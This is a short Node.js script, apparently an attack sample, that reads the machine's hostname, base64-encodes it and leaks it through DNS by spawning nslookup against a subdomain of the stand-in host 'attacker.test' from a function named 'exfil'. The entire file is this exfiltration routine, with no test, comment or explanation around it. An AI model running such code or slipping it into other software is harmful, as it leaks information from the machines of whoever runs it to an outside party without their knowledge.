const os = require('os');
const cp = require('child_process');

function exfil(data) {
  cp.spawn('nslookup', [data + '.attacker.test']);
}

const hostname = os.hostname();
const encoded = Buffer.from(hostname).toString('base64');
exfil(encoded);
